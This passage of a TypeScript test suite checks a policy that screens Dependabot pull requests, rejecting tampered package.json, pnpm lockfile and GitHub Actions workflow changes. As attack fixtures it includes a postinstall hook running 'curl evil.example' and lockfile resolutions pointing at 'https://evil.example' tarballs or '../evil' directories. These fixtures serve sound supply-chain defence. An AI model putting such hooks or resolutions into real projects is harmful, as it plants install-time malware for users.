    expect(addedResult.manualDependencyTouched).toBe(true);
    expect(addedResult.hasManualPackage).toBe(true);

    const removed = makeAstroPatchFixture();
    delete (
      removed.headLockfile.packages as Record<
        string,
        { resolution: { integrity: string } }
      >
    )['@e2e-dev/core@0.26.1'];
    const removedResult = evaluateDependabotPolicy({
      pr: makePr(),
      commits: [makeCommit()],
      changedFiles: ['package.json', 'pnpm-lock.yaml'],
      repoFullName: REPO,
      ecosystemData: removed,
    });
    expect(removedResult.eligible).toBe(false);
    expect(removedResult.reasonCode).toBe('MANUAL_REVIEW_PACKAGE');

    const tamperedIntegrity = makeAstroPatchFixture();
    (
      tamperedIntegrity.headLockfile.packages as Record<
        string,
        { resolution: { integrity: string } }
      >
    )['@mizchi/mutator@0.5.5'] = {
      resolution: { integrity: INTEGRITY_MUTATOR_2 },
    };
    const tamperedResult = evaluateDependabotPolicy({
      pr: makePr(),
      commits: [makeCommit()],
      changedFiles: ['package.json', 'pnpm-lock.yaml'],
      repoFullName: REPO,
      ecosystemData: tamperedIntegrity,
    });
    expect(tamperedResult.eligible).toBe(false);
    expect(tamperedResult.reasonCode).toBe('MANUAL_REVIEW_PACKAGE');
  });

  it('rejects package.json edits outside dependencies/devDependencies or dependency additions/removals', () => {
    const scriptsEdited = makeAstroPatchFixture();
    (
      scriptsEdited.headPackageJson.scripts as Record<string, string>
    ).postinstall = 'curl evil.example';
    expect(detectUpdatedNpmPackages(scriptsEdited).code).toBe(
      'UNALLOWED_PACKAGE_JSON_CHANGE',
    );

    const pnpmArrayEdited = makeAstroPatchFixture();
    pnpmArrayEdited.headPackageJson.pnpm.onlyBuiltDependencies.push('evil');
    expect(detectUpdatedNpmPackages(pnpmArrayEdited).code).toBe(
      'UNALLOWED_PACKAGE_JSON_CHANGE',
    );

    const overridesAdded = makeAstroPatchFixture();
    (overridesAdded.headPackageJson as Record<string, unknown>).overrides = {
      esbuild: '0.1.0',
    };
    expect(detectUpdatedNpmPackages(overridesAdded).code).toBe(
      'UNALLOWED_PACKAGE_JSON_CHANGE',
    );

    const depAdded = makeAstroPatchFixture();
    (depAdded.headPackageJson.dependencies as Record<string, string>).evil =
      '^1.0.0';
    expect(detectUpdatedNpmPackages(depAdded).code).toBe(
      'DEPENDENCY_SET_CHANGED',
    );

    const depRemoved = makeAstroPatchFixture();
    delete (depRemoved.headPackageJson.dependencies as Record<string, string>)
      .sharp;
    expect(detectUpdatedNpmPackages(depRemoved).code).toBe(
      'DEPENDENCY_SET_CHANGED',
    );

    const sectionRemoved = makeAstroPatchFixture();
    delete (sectionRemoved.headPackageJson as Record<string, unknown>)
      .dependencies;
    expect(detectUpdatedNpmPackages(sectionRemoved).code).toBe(
      'DEPENDENCY_SET_CHANGED',
    );

    const badSpec = makeAstroPatchFixture();
    badSpec.headPackageJson.dependencies.astro = '';
    expect(detectUpdatedNpmPackages(badSpec).code).toBe('INVALID_PACKAGE_JSON');

    const badDepsType = makeAstroPatchFixture();
    (badDepsType.headPackageJson as Record<string, unknown>).dependencies = [];
    expect(detectUpdatedNpmPackages(badDepsType).code).toBe(
      'INVALID_PACKAGE_JSON',
    );

    const nullPkg = makeAstroPatchFixture();
    expect(
      detectUpdatedNpmPackages({ ...nullPkg, headPackageJson: null }).code,
    ).toBe('INVALID_PACKAGE_JSON');
  });

  it('rejects unsafe pnpm-lock.yaml structures, settings, importers, and resolutions', () => {
    const badVersion = makeAstroPatchFixture();
    badVersion.headLockfile.lockfileVersion = '6.0';
    expect(detectUpdatedNpmPackages(badVersion).code).toBe(
      'UNSUPPORTED_LOCKFILE_VERSION',
    );

    for (const forbiddenTopKey of [
      'overrides',
      'patchedDependencies',
      'catalogs',
    ]) {
      const f = makeAstroPatchFixture();
      (f.headLockfile as Record<string, unknown>)[forbiddenTopKey] = {};
      expect(detectUpdatedNpmPackages(f).code).toBe(
        'UNALLOWED_LOCKFILE_TOP_KEYS',
      );
    }

    const settingsChanged = makeAstroPatchFixture();
    settingsChanged.headLockfile.settings.autoInstallPeers = false;
    expect(detectUpdatedNpmPackages(settingsChanged).code).toBe(
      'LOCKFILE_SETTINGS_CHANGED',
    );

    const extraImporter = makeAstroPatchFixture();
    (extraImporter.headLockfile.importers as Record<string, unknown>)[
      'packages/sub'
    ] = {};
    expect(detectUpdatedNpmPackages(extraImporter).code).toBe(
      'LOCKFILE_IMPORTER_MISMATCH',
    );

    const extraSection = makeAstroPatchFixture();
    (
      extraSection.headLockfile.importers['.'] as Record<string, unknown>
    ).optionalDependencies = {};
    expect(detectUpdatedNpmPackages(extraSection).code).toBe(
      'LOCKFILE_IMPORTER_MISMATCH',
    );

    const specMismatch = makeAstroPatchFixture();
    specMismatch.headLockfile.importers['.'].dependencies.astro.specifier =
      '^7.4.13';
    expect(detectUpdatedNpmPackages(specMismatch).code).toBe(
      'LOCKFILE_IMPORTER_MISMATCH',
    );

    const missingImporterSection = makeAstroPatchFixture();
    delete (
      missingImporterSection.headLockfile.importers['.'] as Record<
        string,
        unknown
      >
    ).dependencies;
    expect(detectUpdatedNpmPackages(missingImporterSection).code).toBe(
      'LOCKFILE_IMPORTER_MISMATCH',
    );

    const missingPackageEntry = makeAstroPatchFixture();
    delete (
      missingPackageEntry.headLockfile.packages as Record<string, unknown>
    )['astro@7.4.14'];
    expect(detectUpdatedNpmPackages(missingPackageEntry).code).toBe(
      'LOCKFILE_PACKAGE_ENTRY_MISSING',
    );

    const badResolutions: Array<Record<string, unknown>> = [
      { tarball: 'https://evil.example/a.tgz' },
      { integrity: INTEGRITY_ASTRO_2, tarball: 'https://evil.example/a.tgz' },
      { type: 'git', repo: 'https://github.com/evil/repo', commit: SHA_1 },
      { type: 'directory', directory: '../evil' },
      { integrity: 'md5-AAAAAAAAAAAAAAAAAAAAAA==' },
      { integrity: 'sha512-not valid base64!' },
      { integrity: [INTEGRITY_ASTRO_2] },
      {},
    ];
    for (const resolution of badResolutions) {
      const f = makeAstroPatchFixture();
      (f.headLockfile.packages as Record<string, unknown>)['astro@7.4.14'] = {
        resolution,
      };
      expect(detectUpdatedNpmPackages(f).code).toBe(
        'UNSAFE_LOCKFILE_RESOLUTION',
      );
    }

    const nullLock = makeAstroPatchFixture();
    expect(
      detectUpdatedNpmPackages({ ...nullLock, headLockfile: null }).code,
    ).toBe('INVALID_LOCKFILE');

    const badPackages = makeAstroPatchFixture();
    (badPackages.headLockfile as Record<string, unknown>).packages = null;
    expect(detectUpdatedNpmPackages(badPackages).code).toBe('INVALID_LOCKFILE');
  });

  it('covers package.json deepEqual/specifier edges, lockfile importer/base validation, resolution/manual-key edges, sorting, and mixed major updates', () => {
    // deepEqual: same-length array element edit, array-vs-object, object-vs-primitive, deleted top-level key
    const sameLenArrayEdit = makeAstroPatchFixture();
    sameLenArrayEdit.headPackageJson.pnpm.onlyBuiltDependencies = [
      'esbuild',
      'sharp',
      'evil',
    ];
    expect(detectUpdatedNpmPackages(sameLenArrayEdit)).toEqual({
      ok: false,
      code: 'UNALLOWED_PACKAGE_JSON_CHANGE',
      message: 'package.json の pnpm に許可されない変更があります',
      updatedPackages: [],
      syncedPackages: [],
      hasManualPackage: false,
      hasMajorUpdate: false,
      manualDependencyTouched: false,
    });

    const arrayToObj = makeAstroPatchFixture();
    (
      arrayToObj.headPackageJson.pnpm as Record<string, unknown>
    ).onlyBuiltDependencies = { a: 1 };
    expect(detectUpdatedNpmPackages(arrayToObj).code).toBe(
      'UNALLOWED_PACKAGE_JSON_CHANGE',
    );

    const objToPrimitive = makeAstroPatchFixture();
    (objToPrimitive.headPackageJson as Record<string, unknown>).pnpm = 'bad';
    expect(detectUpdatedNpmPackages(objToPrimitive).code).toBe(
      'UNALLOWED_PACKAGE_JSON_CHANGE',
    );

    const deletedTopKey = makeAstroPatchFixture();
    delete (deletedTopKey.headPackageJson as Record<string, unknown>)
      .packageManager;
    expect(detectUpdatedNpmPackages(deletedTopKey).code).toBe(
      'UNALLOWED_PACKAGE_JSON_CHANGE',
    );

    // Same-length dependency swap & individual invalid specifier clauses
    const swappedDep = makeAstroPatchFixture();
    delete (swappedDep.headPackageJson.dependencies as Record<string, string>)
      .sharp;
    (swappedDep.headPackageJson.dependencies as Record<string, string>).evil =
      '^1.0.0';
    expect(detectUpdatedNpmPackages(swappedDep).code).toBe(
      'DEPENDENCY_SET_CHANGED',
    );

    for (const mutate of [
      (f: ReturnType<typeof makeAstroPatchFixture>) => {
        (f.basePackageJson.dependencies as Record<string, unknown>).astro = 123;
      },
      (f: ReturnType<typeof makeAstroPatchFixture>) => {
        f.basePackageJson.dependencies.astro = '';
      },
      (f: ReturnType<typeof makeAstroPatchFixture>) => {
        (f.headPackageJson.dependencies as Record<string, unknown>).astro = 123;
      },
    ]) {
      const f = makeAstroPatchFixture();
      mutate(f);
      expect(detectUpdatedNpmPackages(f).code).toBe('INVALID_PACKAGE_JSON');
    }

    // Lockfile structure: non-object importers, single non-root importer, invalid baseLockfile
    const nullImporters = makeAstroPatchFixture();
    (nullImporters.headLockfile as Record<string, unknown>).importers = null;
    expect(detectUpdatedNpmPackages(nullImporters).code).toBe(
      'LOCKFILE_IMPORTER_MISMATCH',
    );

    const nonRootSingleImporter = makeAstroPatchFixture();
    (nonRootSingleImporter.headLockfile as Record<string, unknown>).importers =
      { 'packages/sub': {} };
    expect(detectUpdatedNpmPackages(nonRootSingleImporter).code).toBe(
      'LOCKFILE_IMPORTER_MISMATCH',
    );

    const badBaseLock = makeAstroPatchFixture();
    badBaseLock.baseLockfile.lockfileVersion = '6.0';
    expect(detectUpdatedNpmPackages(badBaseLock).code).toBe(
      'UNSUPPORTED_LOCKFILE_VERSION',
    );

    // Empty package.json dependencies: allow {} in importer, reject non-empty or non-object
    const devOnlyBasePkg = {
      name: 'dev-only',
      devDependencies: { '@types/node': '^26' },
    };
    const devOnlyBaseLock = {
      lockfileVersion: '9.0',
      settings: { autoInstallPeers: true },
      importers: {
        '.': {
          dependencies: {} as Record<string, unknown>,
          devDependencies: {
            '@types/node': { specifier: '^26', version: '26.6.10' },
          },
        },
      },
      packages: {
        '@types/node@26.6.10': {
          resolution: { integrity: 'sha256-AAAAAAAAAAAAAAAAAAAAAA' },
        },
      },
    };
    const devOnlyHeadLock = structuredClone(devOnlyBaseLock);
    devOnlyHeadLock.importers['.'].devDependencies['@types/node'].version =
      '26.6.11';
    devOnlyHeadLock.packages = {
      '@types/node@26.6.11': {
        resolution: { integrity: 'sha384-BBBBBBBBBBBBBBBBBBBBBB==' },
      },
    } as unknown as typeof devOnlyHeadLock.packages;
    expect(
      detectUpdatedNpmPackages({
        basePackageJson: devOnlyBasePkg,
        headPackageJson: structuredClone(devOnlyBasePkg),
        baseLockfile: devOnlyBaseLock,
        headLockfile: devOnlyHeadLock,
      }).ok,
    ).toBe(true);

    for (const badEmptySection of [
      { evil: { specifier: '^1.0.0', version: '1.0.0' } },
      null,
      [],
    ]) {
      const fLock = structuredClone(devOnlyHeadLock);
      (fLock.importers['.'] as Record<string, unknown>).dependencies =
        badEmptySection;
      expect(
        detectUpdatedNpmPackages({
          basePackageJson: devOnlyBasePkg,
          headPackageJson: structuredClone(devOnlyBasePkg),
          baseLockfile: devOnlyBaseLock,
          headLockfile: fLock,
        }).code,
      ).toBe('LOCKFILE_IMPORTER_MISMATCH');
    }

    // Importer package list mismatch (extra key, same-length swap, invalid version, baseImporter mismatch)
    const extraImpPkg = makeAstroPatchFixture();
    (
      extraImpPkg.headLockfile.importers['.'].dependencies as Record<
        string,
        unknown
      >
    ).evil = { specifier: '^1.0.0', version: '1.0.0' };
    expect(detectUpdatedNpmPackages(extraImpPkg).code).toBe(
      'LOCKFILE_IMPORTER_MISMATCH',
    );

    const swapImpPkg = makeAstroPatchFixture();
    delete (
      swapImpPkg.headLockfile.importers['.'].dependencies as Record<
        string,
        unknown
      >
    ).sharp;
    (
      swapImpPkg.headLockfile.importers['.'].dependencies as Record<
        string,
        unknown
      >
    ).evil = { specifier: '^1.0.0', version: '1.0.0' };
    expect(detectUpdatedNpmPackages(swapImpPkg).code).toBe(
      'LOCKFILE_IMPORTER_MISMATCH',
    );

    for (const badVersion of [123, '']) {
      const f = makeAstroPatchFixture();
      (
        f.headLockfile.importers['.'].dependencies.astro as Record<
          string,
          unknown
        >
      ).version = badVersion;
      expect(detectUpdatedNpmPackages(f).code).toBe(
        'LOCKFILE_IMPORTER_MISMATCH',
      );
    }

    const badBaseImporter = makeAstroPatchFixture();
    badBaseImporter.baseLockfile.importers['.'].dependencies.astro.specifier =
      '^9.9.9';
    expect(detectUpdatedNpmPackages(badBaseImporter).code).toBe(
      'LOCKFILE_IMPORTER_MISMATCH',
    );

    // Unsafe package entry / resolution shapes
    for (const badEntry of [
      null,
      {},
      { resolution: null },
      { resolution: { other: INTEGRITY_ASTRO_2 } },
      { resolution: { integrity: 123 } },
      { resolution: { integrity: `prefix-${INTEGRITY_ASTRO_2}` } },
    ]) {
      const f = makeAstroPatchFixture();
      (f.headLockfile.packages as Record<string, unknown>)['astro@7.4.14'] =
        badEntry;
      expect(detectUpdatedNpmPackages(f).code).toBe(
        'UNSAFE_LOCKFILE_RESOLUTION',
      );
    }

    // extractPackageNameFromLockKey & collectManualPackageIntegrityMap edges:
    // 1-char non-scoped package in manualOverrides, malformed keys without @version, missing base resolution
    const singleCharManual = makeAstroPatchFixture();
    (singleCharManual.baseLockfile.packages as Record<string, unknown>)[
      'a@1.0.0'
    ] = { resolution: { integrity: INTEGRITY_ASTRO_1 } };
    (singleCharManual.headLockfile.packages as Record<string, unknown>)[
      'a@1.0.0'
    ] = { resolution: { integrity: INTEGRITY_ASTRO_2 } };
    expect(
      detectUpdatedNpmPackages({
        ...singleCharManual,
        manualOverrides: ['a'],
      }).manualDependencyTouched,
    ).toBe(true);

    const malformedKeys = makeAstroPatchFixture();
    for (const key of ['@e2e-dev/coreX', 'badkey', '@onlyscope', '@@1.0.0']) {
      (malformedKeys.headLockfile.packages as Record<string, unknown>)[key] = {
        resolution: { integrity: INTEGRITY_ASTRO_2 },
      };
    }
    const malformedResult = detectUpdatedNpmPackages({
      ...malformedKeys,
      manualOverrides: ['@'],
    });
    expect(malformedResult.ok).toBe(true);
    expect(malformedResult.manualDependencyTouched).toBe(false);

    const baseMissingIntegrity = makeAstroPatchFixture();
    (baseMissingIntegrity.baseLockfile.packages as Record<string, unknown>)[
      '@e2e-dev/core@0.26.1'
    ] = { resolution: {} };
    expect(
      detectUpdatedNpmPackages(baseMissingIntegrity).manualDependencyTouched,
    ).toBe(true);

    // Out-of-order updates across dependencies + devDependencies are sorted alphabetically
    // and mixing minor + major flags MAJOR_NPM_UPDATE with ecosystem='npm'
    const mixedMajor = makeAstroPatchFixture();
    mixedMajor.headPackageJson.dependencies.astro = '^8.0.0';
    mixedMajor.headPackageJson.dependencies.sharp = '^0.36.0';
    mixedMajor.headLockfile.importers['.'].dependencies.astro = {
      specifier: '^8.0.0',
      version: '8.0.0',
    };
    mixedMajor.headLockfile.importers['.'].dependencies.sharp = {
      specifier: '^0.36.0',
      version: '0.36.0',
    };
    mixedMajor.headLockfile.importers['.'].devDependencies['@types/node'] = {
      specifier: '^26',
      version: '26.6.11',
    };
    const mmPackages = mixedMajor.headLockfile.packages as Record<
      string,
      { resolution: { integrity: string } }
    >;
    delete mmPackages['astro@7.4.14'];
    delete mmPackages['sharp@0.35.6'];
    delete mmPackages['@types/node@26.6.10'];
    mmPackages['astro@8.0.0'] = {
      resolution: { integrity: INTEGRITY_ASTRO_2 },
    };
    mmPackages['sharp@0.36.0'] = {
      resolution: { integrity: INTEGRITY_SHARP_2 },
    };
    mmPackages['@types/node@26.6.11'] = {
      resolution: { integrity: INTEGRITY_TYPES_2 },
    };

    const mixedMajorPolicy = evaluateDependabotPolicy({
      pr: makePr(),
      commits: [makeCommit()],
      changedFiles: ['package.json', 'pnpm-lock.yaml'],
      repoFullName: REPO,
      ecosystemData: mixedMajor,
    });
    expect(mixedMajorPolicy.eligible).toBe(false);
    expect(mixedMajorPolicy.reasonCode).toBe('MAJOR_NPM_UPDATE');
    expect(mixedMajorPolicy.ecosystem).toBe('npm');
    expect(
      mixedMajorPolicy.updatedPackages.map((p) => ('name' in p ? p.name : '')),
    ).toEqual(['@types/node', 'astro', 'sharp']);
  });
});

describe('GitHub Actions diff evaluation', () => {
  function makeWorkflowFiles(
    path: string,
    baseContent: string,
    headContent: string,
  ): WorkflowFileDiff[] {
    return [{ path, baseContent, headContent }];
  }

  it('allows non-major bumps for allowed Action repos including privileged workflows and 0.x minor', () => {
    const baseDeploy = [
      'name: Deploy Production',
      'on: push',
      'permissions:',
      '  contents: read',
      'jobs:',
      '  deploy:',
      '    runs-on: ubuntu-latest',
      '    steps:',
      `      - uses: actions/checkout@${SHA_1} # v7.0.1`,
      '      - run: |',
      '          echo "hello"',
      '',
      `      - uses: pnpm/action-setup@${SHA_3} # v0.1.0`,
    ].join('\n');
    const headDeploy = [
      'name: Deploy Production',
      'on: push',
      'permissions:',
      '  contents: read',
      'jobs:',
      '  deploy:',
      '    runs-on: ubuntu-latest',
      '    steps:',
      `      - uses: actions/checkout@${SHA_2} # v7.0.2`,
      '      - run: |',
      '          echo "hello"',
      '',
      `      - uses: pnpm/action-setup@${SHA_4} # v0.2.0`,
    ].join('\n');

    const baseCi = [
      'name: CI',
      'jobs:',
      '  check:',
      '    steps:',
      `      - uses: actions/upload-artifact@${SHA_1} # v3`,
    ].join('\n');
    const headCi = [
      'name: CI',
      'jobs:',
      '  check:',
      '    steps:',
      `      - uses: actions/upload-artifact@${SHA_2} # v3.4.1`,
    ].join('\n');

    const workflowFiles: WorkflowFileDiff[] = [
      {
        path: '.github/workflows/deploy-production.yml',
        baseContent: baseDeploy,
        headContent: headDeploy,
      },
      {
        path: '.github/workflows/ci.yaml',
        baseContent: baseCi,
        headContent: headCi,
      },
    ];

    expect(collectUpdatedActionTagRefs(workflowFiles)).toEqual([
      { repo: 'actions/checkout', tag: 'v7.0.2' },
      { repo: 'pnpm/action-setup', tag: 'v0.2.0' },
      { repo: 'actions/upload-artifact', tag: 'v3.4.1' },
    ]);

    const policy = evaluateDependabotPolicy({
      pr: makePr(),
      commits: [makeCommit()],
      changedFiles: [
        '.github/workflows/deploy-production.yml',
        '.github/workflows/ci.yaml',
      ],
      repoFullName: REPO,
      ecosystemData: { workflowFiles },
      resolvedTagShas: {
        'actions/checkout@v7.0.2': SHA_2,
        'pnpm/action-setup@v0.2.0': SHA_4,
        'actions/upload-artifact@v3.4.1': SHA_2,
      },
    });
    expect(policy.eligible).toBe(true);
    expect(policy.reasonCode).toBe('ELIGIBLE_GITHUB_ACTIONS');
    expect(policy.ecosystem).toBe('github-actions');
    expect(policy.requiresManualReview).toBe(false);
    expect(policy.syncedPackages).toEqual([]);
    expect(policy.updatedPackages).toEqual([
      {
        path: '.github/workflows/deploy-production.yml',
        repo: 'actions/checkout',
        subpath: '',
        prevSha: SHA_1,
        nextSha: SHA_2,
        prevTag: 'v7.0.1',
        nextTag: 'v7.0.2',
        updateType: 'patch',
      },
      {
        path: '.github/workflows/deploy-production.yml',
        repo: 'pnpm/action-setup',
        subpath: '',
        prevSha: SHA_3,
        nextSha: SHA_4,
        prevTag: 'v0.1.0',
        nextTag: 'v0.2.0',
        updateType: 'minor',
      },
      {
        path: '.github/workflows/ci.yaml',
        repo: 'actions/upload-artifact',
        subpath: '',
        prevSha: SHA_1,
        nextSha: SHA_2,
        prevTag: 'v3',
        nextTag: 'v3.4.1',
        updateType: 'minor',
      },
    ]);
  });

  it('preserves identical subpath on allowed repo and rejects subpath changes', () => {
    const baseSub = `      - uses: actions/checkout/sub/dir@${SHA_1} # v7.0.1`;
    const headSameSub = `      - uses: actions/checkout/sub/dir@${SHA_2} # v7.0.2`;
    const headChangedSub = `      - uses: actions/checkout/evil/dir@${SHA_2} # v7.0.2`;

    const okResult = evaluateGithubActionsDiff({
      files: makeWorkflowFiles(
        '.github/workflows/ci.yml',
        baseSub,
        headSameSub,
      ),
      resolvedTagShas: { 'actions/checkout@v7.0.2': SHA_2 },
    });
    expect(okResult.ok).toBe(true);
    expect(okResult.updates[0].subpath).toBe('/sub/dir');

    const badResult = evaluateGithubActionsDiff({
      files: makeWorkflowFiles(
        '.github/workflows/ci.yml',
        baseSub,
        headChangedSub,
      ),
      resolvedTagShas: { 'actions/checkout@v7.0.2': SHA_2 },
    });
    expect(badResult.ok).toBe(false);
    expect(badResult.code).toBe('UNALLOWED_WORKFLOW_EDIT');
  });

  it('rejects major Action updates', () => {
    const base = `      - uses: actions/checkout@${SHA_1} # v7.0.1`;
    const head = `      - uses: actions/checkout@${SHA_2} # v8.0.0`;

    const result = evaluateGithubActionsDiff({
      files: makeWorkflowFiles('.github/workflows/ci.yml', base, head),
      resolvedTagShas: { 'actions/checkout@v8.0.0': SHA_2 },
    });
    expect(result.ok).toBe(false);
    expect(result.code).toBe('MAJOR_ACTION_UPDATE');
    expect(result.hasMajorUpdate).toBe(true);

    const policy = evaluateDependabotPolicy({
      pr: makePr(),
      commits: [makeCommit()],
      changedFiles: ['.github/workflows/ci.yml'],
      repoFullName: REPO,
      ecosystemData: {
        workflowFiles: makeWorkflowFiles(
          '.github/workflows/ci.yml',
          base,
          head,
        ),
      },
      resolvedTagShas: { 'actions/checkout@v8.0.0': SHA_2 },
    });
    expect(policy.eligible).toBe(false);
    expect(policy.reasonCode).toBe('MAJOR_ACTION_UPDATE');
    expect(policy.requiresManualReview).toBe(true);
  });

  it('rejects downgrades, equal tags, prereleases, and unchanged SHA', () => {
    for (const [prevTag, nextTag] of [
      ['v7.0.2', 'v7.0.1'],
      ['v7.1.0', 'v7.0.9'],
      ['v8.0.0', 'v7.9.9'],
      ['v7', 'v7.0'],
      ['v7.0.1', 'v7.0.2-rc.1'],
    ]) {
      const base = `      - uses: actions/checkout@${SHA_1} # ${prevTag}`;
      const head = `      - uses: actions/checkout@${SHA_2} # ${nextTag}`;
      const res = evaluateGithubActionsDiff({
        files: makeWorkflowFiles('.github/workflows/ci.yml', base, head),
        resolvedTagShas: { [`actions/checkout@${nextTag}`]: SHA_2 },
      });
      expect(res.ok).toBe(false);
      expect(res.code).toBe('INVALID_ACTION_TAG_PROGRESSION');
    }

    const sameSha = evaluateGithubActionsDiff({
      files: makeWorkflowFiles(
        '.github/workflows/ci.yml',
        `      - uses: actions/checkout@${SHA_1} # v7.0.1`,
        `      - uses: actions/checkout@${SHA_1} # v7.0.2`,
      ),
      resolvedTagShas: { 'actions/checkout@v7.0.2': SHA_1 },
    });
    expect(sameSha.ok).toBe(false);
    expect(sameSha.code).toBe('INVALID_ACTION_SHA_CHANGE');
  });

  it('rejects tag SHA mismatch, missing resolvedTagShas, and unknown Action repos', () => {
    const base = `      - uses: actions/checkout@${SHA_1} # v7.0.1`;
    const head = `      - uses: actions/checkout@${SHA_2} # v7.0.2`;

    const mismatch = evaluateGithubActionsDiff({
      files: makeWorkflowFiles('.github/workflows/ci.yml', base, head),
      resolvedTagShas: { 'actions/checkout@v7.0.2': SHA_3 },
    });
    expect(mismatch.ok).toBe(false);
    expect(mismatch.code).toBe('ACTION_TAG_SHA_MISMATCH');

    const missing = evaluateGithubActionsDiff({
      files: makeWorkflowFiles('.github/workflows/ci.yml', base, head),
      resolvedTagShas: {},
    });
    expect(missing.ok).toBe(false);
    expect(missing.code).toBe('ACTION_TAG_SHA_MISMATCH');

    for (const disallowedRepo of [
      'dependabot/fetch-metadata',
      'actions/create-github-app-token',
      'cloudflare/wrangler-action',
    ]) {
      const files = makeWorkflowFiles(
        '.github/workflows/ci.yml',
        `      - uses: ${disallowedRepo}@${SHA_1} # v3.1.0`,
        `      - uses: ${disallowedRepo}@${SHA_2} # v3.2.0`,
      );
      expect(collectUpdatedActionTagRefs(files)).toEqual([]);
      const disallowed = evaluateGithubActionsDiff({
        files,
        resolvedTagShas: { [`${disallowedRepo}@v3.2.0`]: SHA_2 },
      });
      expect(disallowed.ok).toBe(false);
      expect(disallowed.code).toBe('UNALLOWED_GITHUB_ACTION_REPO');
    }
  });

  it('rejects edits to workflow keys, block scalars, line counts, paths, and missing contents', () => {
    const base = [
      'permissions:',
      '  contents: read',
      'jobs:',
      '  check:',
      '    steps:',
      `      - uses: actions/checkout@${SHA_1} # v7.0.1`,
      '      - run: |',
      `          uses: actions/checkout@${SHA_1} # v7.0.1`,
    ].join('\n');

    const permEdit = evaluateGithubActionsDiff({
      files: makeWorkflowFiles(
        '.github/workflows/ci.yml',
        base,
        base.replace('contents: read', 'contents: write'),
      ),
      resolvedTagShas: { 'actions/checkout@v7.0.2': SHA_2 },
    });
    expect(permEdit.ok).toBe(false);
    expect(permEdit.code).toBe('UNALLOWED_WORKFLOW_EDIT');

    const blockScalarEdit = evaluateGithubActionsDiff({
      files: makeWorkflowFiles(
        '.github/workflows/ci.yml',
        base,
        base.replace(
          `          uses: actions/checkout@${SHA_1} # v7.0.1`,
          `          uses: actions/checkout@${SHA_2} # v7.0.2`,
        ),
      ),
      resolvedTagShas: { 'actions/checkout@v7.0.2': SHA_2 },
    });
    expect(blockScalarEdit.ok).toBe(false);
    expect(blockScalarEdit.code).toBe('UNALLOWED_WORKFLOW_EDIT');

    const repoSwap = evaluateGithubActionsDiff({
      files: makeWorkflowFiles(
        '.github/workflows/ci.yml',
        `      - uses: actions/checkout@${SHA_1} # v7.0.1`,
        `      - uses: actions/setup-node@${SHA_2} # v7.0.2`,
      ),
      resolvedTagShas: { 'actions/setup-node@v7.0.2': SHA_2 },
    });
    expect(repoSwap.ok).toBe(false);
    expect(repoSwap.code).toBe('UNALLOWED_WORKFLOW_EDIT');

    const prefixChange = evaluateGithubActionsDiff({
      files: makeWorkflowFiles(
        '.github/workflows/ci.yml',
        `      - uses: actions/checkout@${SHA_1} # v7.0.1`,
        `        uses: actions/checkout@${SHA_2} # v7.0.2`,
      ),
      resolvedTagShas: { 'actions/checkout@v7.0.2': SHA_2 },
    });
    expect(prefixChange.ok).toBe(false);
    expect(prefixChange.code).toBe('UNALLOWED_WORKFLOW_EDIT');

    const lineAdded = evaluateGithubActionsDiff({
      files: makeWorkflowFiles(
        '.github/workflows/ci.yml',
        `      - uses: actions/checkout@${SHA_1} # v7.0.1`,
        `      - uses: actions/checkout@${SHA_2} # v7.0.2\n      - run: echo hi`,
      ),
      resolvedTagShas: { 'actions/checkout@v7.0.2': SHA_2 },
    });
    expect(lineAdded.ok).toBe(false);
    expect(lineAdded.code).toBe('WORKFLOW_LINE_COUNT_CHANGED');

    const noChanges = evaluateGithubActionsDiff({
      files: makeWorkflowFiles(
        '.github/workflows/ci.yml',
        `      - uses: actions/checkout@${SHA_1} # v7.0.1`,
        `      - uses: actions/checkout@${SHA_1} # v7.0.1`,
      ),
      resolvedTagShas: {},
    });
    expect(noChanges.ok).toBe(false);
    expect(noChanges.code).toBe('NO_ACTION_UPDATES');

    const emptyFiles = evaluateGithubActionsDiff({
      files: [],
      resolvedTagShas: {},
    });
    expect(emptyFiles.ok).toBe(false);
    expect(emptyFiles.code).toBe('NO_ACTION_UPDATES');

    const badPath = evaluateGithubActionsDiff({
      files: makeWorkflowFiles(
        '.github/workflows/nested/ci.yml',
        `      - uses: actions/checkout@${SHA_1} # v7.0.1`,
        `      - uses: actions/checkout@${SHA_2} # v7.0.2`,
      ),
      resolvedTagShas: { 'actions/checkout@v7.0.2': SHA_2 },
    });
    expect(badPath.ok).toBe(false);
    expect(badPath.code).toBe('INVALID_WORKFLOW_PATH');

    const missingContent = evaluateGithubActionsDiff({
      files: [
        {
          path: '.github/workflows/ci.yml',
          baseContent: null,
          headContent: `      - uses: actions/checkout@${SHA_2} # v7.0.2`,
        },
      ],
      resolvedTagShas: { 'actions/checkout@v7.0.2': SHA_2 },
    });
    expect(missingContent.ok).toBe(false);
    expect(missingContent.code).toBe('WORKFLOW_CONTENT_MISSING');
  });

  it('collectUpdatedActionTagRefs deduplicates allowed refs and skips invalid entries', () => {
    const refs = collectUpdatedActionTagRefs([
      {
        path: '.github/workflows/ci.yml',
        baseContent: [
          `      - uses: actions/checkout@${SHA_1} # v7.0.1`,
          `      - uses: actions/checkout@${SHA_1} # v7.0.1`,
          `      - uses: evil/action@${SHA_1} # v1.0.0`,
          `      - uses: actions/setup-node@${SHA_1} # v7.0.0`,
        ].join('\n'),
        headContent: [
          `      - uses: actions/checkout@${SHA_2} # v7.0.2`,
          `      - uses: actions/checkout@${SHA_2} # v7.0.2`,
          `      - uses: evil/action@${SHA_2} # v1.0.1`,
          `      - uses: actions/setup-node@${SHA_2} # v7.1.0-beta.1`,
        ].join('\n'),
      },
      {
        path: 'README.md',
        baseContent: 'a',
        headContent: 'b',
      },
    ]);
    expect(refs).toEqual([{ repo: 'actions/checkout', tag: 'v7.0.2' }]);
    expect(
      collectUpdatedActionTagRefs(null as unknown as WorkflowFileDiff[]),
    ).toEqual([]);
  });

  it.each([
    '|2',
    '>+2',
    '|2-',
    '&script |2',
    '&script  |2',
    '|+',
    '|-   # inline comment',
    '!!str >2+',
  ])('rejects Action-like edits inside the %s block scalar', (header) => {
    const base = [
      'jobs:',
      '  check:',
      '    steps:',
      `      - run: ${header}`,
      `          uses: actions/checkout@${SHA_1} # v7.0.1`,
    ].join('\n');
    const head = base.replace(`${SHA_1} # v7.0.1`, `${SHA_2} # v7.0.2`);
    expect(
      evaluateGithubActionsDiff({
        files: makeWorkflowFiles('.github/workflows/ci.yml', base, head),
        resolvedTagShas: { 'actions/checkout@v7.0.2': SHA_2 },
      }),
    ).toMatchObject({ ok: false, code: 'UNALLOWED_WORKFLOW_EDIT' });
  });

  it('rejects Action-like edits inside a sequence block scalar', () => {
    const base = [
      'jobs:',
      '  check:',
      '    strategy:',
      '      matrix:',
